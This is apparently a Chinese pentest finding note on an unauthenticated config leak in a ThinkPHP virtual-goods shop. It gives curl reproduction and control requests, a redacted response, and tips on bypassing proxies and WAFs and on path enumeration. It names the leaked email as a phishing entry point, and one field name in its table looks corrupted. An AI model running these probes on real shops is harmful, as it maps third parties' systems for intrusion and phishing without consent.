# 秋风发卡系 /shopApi/System/config 零鉴权配置泄露（跨 app 白名单第三个副本）

## 适用面 / 指纹

- 目标为 PHP 发卡 / 虚拟商品商城（ThinkPHP 8），路由族按 app 拆成三套前缀：
  `/shopApi/`（买家前台）、`/merchantApi/`（商家端）、`/adminApi/`（管理端）。
- 响应包裹：shopApi 为 `{"code":1,"msg":"success","time":<unix>,"data":{...}}`；
  adminApi 为 `{"code":200,"msg":"success","data":{...}}`。`code` 语义不同，别混用判据。
- 关键机制：鉴权白名单是**按 app 分别配置**的，每套里只有 `System/config` 这一个 action
  被精确放行；其余 action 要么 nginx 404（控制器/方法不存在），要么被后台路径闸门拦下。
- 已知存在三份同构副本：`/shopApi/System/config`、`/merchantApi/System/config`、
  `/adminApi/System/config`。三份顶层键除 `website` 外交集为空 —— 每个 app 只吐出自己那一半。

## 前置条件

- 目标 HTTPS 可达。
- **零账号、零 Cookie、零 Token**，请求体只要 `{}`。
- **必须直连**：`curl --noproxy '*' -4 -k`。经平台 mitm 代理访问该域时 TLS 握手会 EOF
  （curl 返回 code=000），走代理等于把结论做成全阴性。
- 请求头 `Content-Type: application/json`。

## 复现（主判据，一发定论）

```bash
T=https://<target>
curl -sS -k -4 --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  "$T/shopApi/System/config" -w '\n[%{http_code} %{size_download}B]\n'
```

命中回显（本实例 200 / 2640B，字段已脱敏）：

```json
{"code":1,"msg":"success","time":1794347313,"data":{
  "website":{
    "title":"<SITE_TITLE>",
    "logo":"https://<CDN_HOST>/<HASH>.png",
    "copy_right":"<OPERATOR_COMPANY>",
    "icp_number":"<ICP_NUMBER>",
    "icp_cert":"<ICP_EDITION_NUMBER>",
    "site_open":1,"site_status":1,"site_close_tip":"站点维护中 预计三十分后开启"
  },
  "kefu":{
    "email":"<KEFU_EMAIL>",            // 真实客服邮箱：本次最直接的社工/钓鱼入口
    "mobile":"请扫二维码添加企业微信客服",
    "qq":"请扫二维码添加企业微信客服",
    "weixin":"请扫二维码添加企业微信客服",
    "qrcode":"https://<CDN_HOST>/<HASH>.png",
    "order_query_show_kefu":0
  },
  "nav":[                                // 4 条，前台导航全量
    {"id":1,"name":"网站首页","href":"/","type":"C"},
    {"id":2,"name":"订单查询","href":"/order"},
    {"id":3,"name":"禁售目录","href":"/article/alias/forbid-sale"},
    {"id":4,"name":"常见问题","href":"/company/faq"}
  ],
  "order":{
    "order_complaint_email_verify":0,
    "order_query_tips":"<下单/投诉提示富文本>"
  }
}}
```

判据（三条同时满足）：HTTP 200；`code=1`；`data.kefu.email` 是真实邮箱形态且
`data.nav[]` 非空。只满足「200 + JSON」不算命中，必须是业务字段真的下发。

大小写不敏感：`/shopApi/system/config` 与 `/shopApi/System/config` 响应逐字节相同
（本次实测均 2640B），枚举时不要因为大小写变小写就判不存在。

## 必须做的三组对照（不做会把性质判错）

### 1) 同 app 相邻 action 不存在 → 证明不是"整站无鉴权"

```bash
curl -sS -k -4 --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' "$T/shopApi/System/index"
curl -sS -k -4 --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' "$T/shopApi/System/info"
# → HTTP 404 nginx File Not Found (2308B HTML)，不是 JSON
# /shopApi/config（不带 System）、/shopApi/user/userinfo、/shopApi/ChannelAccount/list 同样 nginx 404
```

结论：`shopApi` 下只有 `System/config` 这一条精确路径被放行。

### 2) adminApi 相邻 action 被后台路径闸门拦 → 坐实白名单是 action 级

```bash
curl -sS -k -4 --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' "$T/adminApi/System/index"
# → HTTP 200, 85B {"code":500,"msg":"请使用正确的后台路径访问","data":[]}
```

`/adminApi/System/{index,info,setting,menu,base,getConfig,configInfo,path,loginPath}`
九个 action 一律 85B 同一句话，只有 `/adminApi/System/config` 返回 200。

### 3) 跨 app 差分 → 每个 app 只露一半

| app | 实际字节数 | 独有顶层键 |
|---|---|---|
| `/shopApi/System/config` | 2640B | `kefu.email`（真实邮箱）、`kefu.qrcode/order_query_show_kefu/work_weixin`、`nav[1..4]`、`order.order_query_tips` |
| `/merchantApi/System/config` | — | `system.{host,domain,shop_domain}`、`register.*`（7 项，含邀请码获取地址、spread_invite_status）、`auth.*`（6 项）、`invite.{open_mode,spread_rate}`、`pay.merchant_page_tips`、`mp.open`、`soucommand execution validation.square_status`、`js[0]` |
| `/adminApi/System/config` | 2557B | `system.menu[0..4]`（后台完整功能面：订单列表/投诉管理/提现管理/收款渠道/每日提现统计，含 component 路径与 menu id）、`js=[]` |

三份除 `website` 外交集为空。

**阴性结论（同样要落库，避免后续重复试）**：三份差集的并集里**都没有**
`admin_login_path` / `admin_path` / `manage_path`、数据库连接串、SMTP 账号口令、
云存储（七牛/OSS）AK-SK、支付商户号、任何会话凭据。
⇒ `System/config` 不是拿后台真实路径与基础设施凭据的正路，别再在 config 上猜字段。

## 影响判定与定级

- 泄露：真实客服邮箱（可直接用于定向社工/钓鱼）、运营主体与 ICP/增值电信许可号、
  注册与邀请分成策略（merchantApi 侧）、前台导航与禁售目录路径、下单/投诉提示。
- 未泄露：数据库、SMTP、云存储密钥、支付密钥、管理员路径、会话凭据。
- 定级 **low**（info-expose）。价值在修复口径与侦察面，不在直接拿权限。

## 假阴性排查

1. **code=000 / TLS EOF**：90% 是走了代理。`--noproxy '*'`，必要时再 `env -u https_proxy -u http_proxy -u all_proxy`；确认不是 Cloudflare 挑战页（返回 HTML 而非 JSON 即为挑战页）。
2. **416/412 或 HTML 大响应**：Cloudflare/WAF 拦截，换直连出口或降频。
3. **全部 404**：不是秋风发卡系，或 app 前缀被改。从商城前台/商家端/管理端 SPA bundle 里
   `grep -oE '(shopApi|merchantApi|adminApi)/[A-Za-z]+/[A-Za-z]+'` 重新提取路径清单。
4. **只有 `website` 没有 `kefu`**：可能命中的是 adminApi 或 merchantApi 副本 —— 看字节数与顶层键区分，别误报。
5. **拿 200 但 `data:[]`**：多为被闸门拦的伪 200（`code` 为 500），按 `code` 字段判定而不是只看 HTTP 状态。

## 修复口径

三套 app 的 `System/config` 必须**一起**收进鉴权（同一后端、同一份白名单机制），
只补 shopApi 会留下 merchantApi / adminApi 两个同构暴露点。

## 操作纪律

- 全程只读，只发 `System/config` 与相邻 action 的对照请求，不碰任何 save/update 接口。
- 串行、低频；遇 429/拦截即停。
- 正文中的运营主体、ICP 号、真实客服邮箱均已脱敏，复现不需要这些具体值。